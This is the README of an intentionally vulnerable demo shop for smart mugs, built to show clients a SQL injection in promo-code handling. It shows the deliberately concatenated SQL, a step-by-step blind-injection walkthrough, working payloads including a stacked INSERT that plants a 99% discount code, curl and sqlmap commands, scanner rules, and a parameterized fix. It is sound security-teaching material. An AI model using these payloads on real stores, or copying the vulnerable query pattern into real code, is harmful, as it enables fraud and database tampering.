# MugStore — Security Demonstration Store

An isolated, polished demo e-commerce site for **connected (smart) mugs** — app-controlled,
self-heating, Bluetooth — used to show clients a real, high-impact web vulnerability in a way
non-technical stakeholders immediately understand. The connected-device theme ties the demo to
IoT / product security.

The demonstrated flaw is a **SQL injection (CWE-89, OWASP A03:2021 — Injection)** in the
promo-code handling. It replaces the project's earlier business-logic flaw (server trusting a
client-supplied discount), which is now fixed — the discount is derived server-side from the
promo code. The weakness is that the promo code flows into **string-concatenated SQL**.

> ⚠️ **Fictional products, simulated payments. Never deploy publicly or process real transactions.**
> The vulnerability is intentional and exists only for authorized penetration-testing / client demos.

## Stack

* **Backend:** Node.js (22+) + **Express**
* **Database:** **SQLite** via Node's built-in `node:sqlite` (`DatabaseSync`) — no native build needed, file `mugstore.db`
* **Frontend:** raw HTML / CSS / JS (plus a small Three.js mug-scroll hero)
* **Admin:** `/admin` accounting view — lists every persisted order with totals and revenue

### Database tables

| Table | Purpose |
|---|---|
| `products` | Catalog (7 items: 5 smart mugs + 2 accessories). |
| `promo_codes` | `code`, `discount_percent`, `label`, `active` (0 = disabled / internal). |
| `promo_attempts` | **Analytics log** of every code a visitor tries — written with a concatenated `db.exec()` (the stacked-injection sink). |
| `orders` / `order_items` | Persisted orders; the fraudulent order becomes a real record here. |

### Seeded promo codes

| Code | Discount | Active | Notes |
|---|---|---|---|
| `WELCOME10` | 10% | ✅ yes | The only legitimate, public code. |
| `STAFF50` | 50% | ❌ no | Internal — must never apply through normal validation. |
| `LAUNCH40` | 40% | ❌ no | Campaign not started. |

The disabled codes exist so the demo can **reach them via injection** (bypassing the `active = 1`
filter), and the headline move is to **create a brand-new code that isn't in the seed at all**.

## Run

```bash
cd mugstore
npm install        # installs Express (SQLite is built into Node 22+)
npm run seed       # creates & seeds mugstore.db (products + promo codes)
npm start          # or: node server.js
```

* Store:  **http://localhost:4000**
* Admin:  **http://localhost:4000/admin**

Orders persist in `mugstore.db` and survive restarts. To reset the demo, delete `mugstore.db`
(and `mugstore.db-wal` / `mugstore.db-shm`) and re-run `npm run seed`. These files are
git-ignored — a fresh clone rebuilds them from the seed.

---

## Where the flaw lives

`server.js` concatenates the user-supplied code straight into SQL, **inside the request
handlers** (where `req.body` is in scope). There are **two injectable sinks**:

### 1. `SELECT` lookup — concatenated `db.prepare()` (read / bypass)

In `POST /api/apply-promo` (and the same query in `POST /api/checkout`):

```js
const code = String(req.body.code ?? '').toUpperCase().trim();
db.prepare(
  `SELECT code, discount_percent, label
   FROM promo_codes
   WHERE code = '${code}' AND active = 1`        // ← code is concatenated
).get();
```

The code is validated server-side and only `active` codes are meant to apply — but the value is
concatenated, so a crafted code bypasses the `active = 1` filter or fabricates a discount.
(`prepare().get()` runs a single statement, so this sink **reads**, it can't write.)

### 2. Attempt log — concatenated `db.exec()` (stacked → write)

Also in `POST /api/apply-promo`, and it runs **first**:

```js
const attempted = String(req.body.code ?? '').trim();
db.exec(`INSERT INTO promo_attempts (code) VALUES ('${attempted}')`);   // ← db.exec runs MULTIPLE statements
```

Unlike `prepare().get()`, `db.exec()` executes **stacked statements** — so a payload can close the
`INSERT` and append its own, e.g. create a **new, persistent, active promo code**.

> **Note:** the SQL is built in the handler on purpose. If you hide the concatenation behind a
> helper function that only receives the raw string, a free-tier SAST taint scan (intraprocedural)
> stops following the user input and **misses the bug** — see the scanner section below.

---

## Exploiting it from scratch (attacker walkthrough)

This is how a tester reaches the headline payload **without knowing the source code** — probing a
black box one request at a time. Every request is a JSON `POST /api/apply-promo` with body
`{"code":"…"}`.

### Step 0 — Baseline: learn the two normal responses

Send a real code and a nonsense code so you know what "yes" and "no" look like:

| Input | Response | Meaning |
|---|---|---|
| `WELCOME10` | **200** `{ ok:true, discountPercent:10 }` | a matching, active code was found |
| `NOPE` | **404** `{ ok:false, "Invalid promo code" }` | nothing matched |

So the app leaks a **1-bit answer**: `200` = "a row matched", `404` = "no row matched". Remember that.

### Step 1 — Probe: is the input going into SQL?

Send a single quote as the code:

```json
{"code":"'"}
```

→ **404**. On its own that proves nothing (errors are swallowed by `try/catch`, so a broken query
just looks like "no match"). You can't rely on error messages here — this is a **blind** target. So
instead of errors, you use the response as an oracle.

### Step 2 — Confirm the injection with the 200-vs-404 boolean oracle

Take a code you *know* works (`WELCOME10`) and append a condition you control. Behind the scenes the
query is `… WHERE code = '<input>' AND active = 1`, so your text lands inside the quotes:

| Input | Query becomes | Result |
|---|---|---|
| `WELCOME10` | `code = 'WELCOME10' AND active = 1` | **200** (works) |
| `WELCOME10' AND '1'='2` | `code = 'WELCOME10' AND '1'='2' AND active = 1` | **404** — I broke it with a **false** condition |
| `WELCOME10' AND '1'='1` | `code = 'WELCOME10' AND '1'='1' AND active = 1` | **200** — …and fixed it with a **true** one |

You changed **only `1=1` vs `1=2`** and the response flipped. A safe (parameterized) app would treat
the whole string as a literal code *name* and return **404 for both** — there is no code literally
named `WELCOME10' AND '1'='2`. The flip proves the server is **evaluating your logic as SQL**: that
is the vulnerability, confirmed with no error message.

### Step 3 — Escalate from "yes/no" to reading hidden data

Now that you know injected logic runs, bypass the `active = 1` filter to reach the disabled internal
codes you shouldn't see:

```
x' OR code='STAFF50' --
```

→ **200**, `STAFF50`, **50%** — a code seeded with `active = 0`. The `--` comments out the rest of
the query (including `AND active = 1`). You can also enumerate the schema with a `UNION` (the lookup
upper-cases input, so lower-case any string literals, e.g. `LOWER('promo_codes')`).

### Step 4 — Escalate from read to write (the persistent code)

The lookup sink only **reads**. But the attempt-logging sink uses `db.exec()`, which runs **stacked
statements** — so you can close its `INSERT` and append your own to plant a brand-new, active code.
That's the headline payload in the next section.

> **In short:** `'` (does input reach SQL?) → `1=1` vs `1=2` (confirm it executes) → `OR …--`
> (read what's hidden) → stacked `INSERT` (write your own code). Each step only needs the 200/404
> oracle you found in Step 0.

---

## The injection payloads

All are sent as the `code` value to **`POST /api/apply-promo`** (JSON body `{"code":"…"}`),
e.g. from Burp Suite Repeater.

### ★ Create a persistent attacker code (the headline demo)

```
x'); INSERT INTO promo_codes (code,discount_percent,label,active) VALUES ('HACKED',99,'Attacker code',1); --
```

Full JSON body:

```json
{"code":"x'); INSERT INTO promo_codes (code,discount_percent,label,active) VALUES ('HACKED',99,'Attacker code',1); --"}
```

The response still says **`Invalid promo code`** (the `SELECT` errors on the malformed value) —
but the stacked `INSERT` in the attempt-logging sink already ran. `HACKED` is now a real,
**active 99% code** in the database and works by name like any legitimate one.

### Other payloads (read-only, via the `SELECT` sink)

| Goal | Payload |
|---|---|
| Activate a disabled internal code | `x' OR code='STAFF50' --` |
| Fabricate a one-off discount (no DB write) | `' UNION SELECT 'HACK',90,'x' --` |

---

## The client demo (step by step)

The recorded walkthrough uses **Burp Suite** against `POST /api/apply-promo`:

1. **The code doesn't exist.** Show the store, then in Burp send `{"code":"HACKED"}` → **404 `Invalid promo code`**. `HACKED` is not a real code.
2. **Inject it.** Send the stacked-`INSERT` payload above → response still says **`Invalid`**, but the code was silently planted in the database.
3. **The code is now active.** Send `{"code":"HACKED"}` again → **`200 OK`, `discountPercent: 99`**. The planted code is a real, active 99% discount.
4. **Use it & show impact.** In the browser, fill a cart (e.g. 1× Aurora + 1× Onyx + 1× Nomad Travel = **€327**), apply `HACKED` → **99% off, total €3.27**, checkout. Open **/admin** — the order is a real database record (€327 → €3.27), indistinguishable from a legitimate sale.

### Quick proof without a proxy (terminal)

Save the injection body to a file so the shell doesn't mangle the quotes:

```bash
cat > inject.json <<'EOF'
{"code":"x'); INSERT INTO promo_codes (code,discount_percent,label,active) VALUES ('HACKED',99,'Attacker code',1); --"}
EOF
```

```bash
# 1) HACKED does not exist yet -> 404 Invalid
curl -s -X POST http://localhost:4000/api/apply-promo \
  -H "Content-Type: application/json" -d '{"code":"HACKED"}'

# 2) Inject — plant a persistent 99% code (response still says "Invalid")
curl -s -X POST http://localhost:4000/api/apply-promo \
  -H "Content-Type: application/json" --data-binary @inject.json

# 3) HACKED is now a real, active code -> 200 OK, discountPercent 99
curl -s -X POST http://localhost:4000/api/apply-promo \
  -H "Content-Type: application/json" -d '{"code":"HACKED"}'

# 4) Check out with it -> €327 of mugs for €3.27
curl -s -X POST http://localhost:4000/api/checkout \
  -H "Content-Type: application/json" \
  -d '{"items":[{"id":"mug-ceramic-white","qty":1},{"id":"mug-matte-black","qty":1},{"id":"mug-travel-steel","qty":1}],"promoCode":"HACKED"}'
```

---

## Finding it with a scanner

### Static analysis (SAST) — OpenGrep / Semgrep

Two rules ship in [`.semgrep/`](.semgrep/) with `npm` shortcuts (needs
[OpenGrep](https://github.com/opengrep/opengrep) or Semgrep on your PATH):

```bash
npm run scan         # all three injection points
npm run scan:write   # only the stacked db.exec() sink (the "create a code" one)
```

**`npm run scan`** → all three sinks (CWE-89):

```
error  node-sqlite-concatenated-sql
    97: db.exec(`INSERT INTO promo_attempts (code) VALUES ('${attempted}')`);   # stacked WRITE sink
   110: WHERE code = '${code}' AND active = 1`                                   # apply-promo SELECT
   138: WHERE code = '${promoCode}' AND active = 1`                              # checkout SELECT
3 findings in 1 file
```

**`npm run scan:write`** → isolates the **write primitive** — the only sink that lets an attacker
*create* a promo code (not just read one), because `db.exec()` runs stacked statements:

```
error  node-sqlite-stacked-exec-write
    97: db.exec(`INSERT INTO promo_attempts (code) VALUES ('${attempted}')`);
1 finding in 1 file
```

The stock community rule `javascript.express.security.injection.tainted-sql-string` (from
`opengrep-rules` / Semgrep's `p/sql-injection`) flags the same three lines — the bundled rules just
keep the demo self-contained. OpenGrep (the open-source fork) and Semgrep use the same rule format
and are interchangeable here.

**Why the code is written this way.** The rule's taint tracking in the free engine is
*intraprocedural* — it follows user input only within a single function. So the SQL is built in
the handler where `req.body` is in scope. Hide the concatenation behind a helper that only receives
the raw string and the free scan **stops following the taint and reports nothing** — a neat
illustration that a clean SAST report doesn't prove the code is safe, only that the scanner didn't
recognise anything.

**It's a real, precedented bug class.** A CVE with the same root cause (a string-concatenated
SQLite query with no parameter binding): **CVE-2025-64104** (LangGraph's SQLite store, fixed in
2.0.11).

### Dynamic analysis (DAST) — black-box

A running-app scanner finds the injectable `code` field regardless of the database library:

```bash
sqlmap -u "http://localhost:4000/api/apply-promo" --method=POST \
  --headers="Content-Type: application/json" \
  --data='{"code":"WELCOME10*"}' --dbms=sqlite --batch
```

Burp Suite Pro's active scanner (or OWASP ZAP) flags the same parameter. The `SELECT` sink is easy
to detect — the `200` vs `404` response is a clear true/false oracle; the stacked-`INSERT` sink is
blind, so a scanner reports "injectable" but you demonstrate the persistent-code impact manually.

---

## The fix (for the "how to remediate" part of the talk)

Use **parameterized queries** everywhere user input touches SQL, and never build statements by
string concatenation. Also don't route user input through `db.exec()` (which allows stacked
statements) — use a single prepared statement.

```js
// SELECT lookup — bind the value; the active filter stays in SQL
const promo = db.prepare(
  'SELECT code, discount_percent, label FROM promo_codes WHERE code = ? AND active = 1'
).get(code);

// Attempt log — prepared statement, one statement only (never db.exec on user input)
db.prepare('INSERT INTO promo_attempts (code) VALUES (?)').run(code);
```

With binding, the payload is stored/compared as a literal string — the `active = 1` filter can't
be bypassed, no stacked statement runs, and `HACKED` is never created.
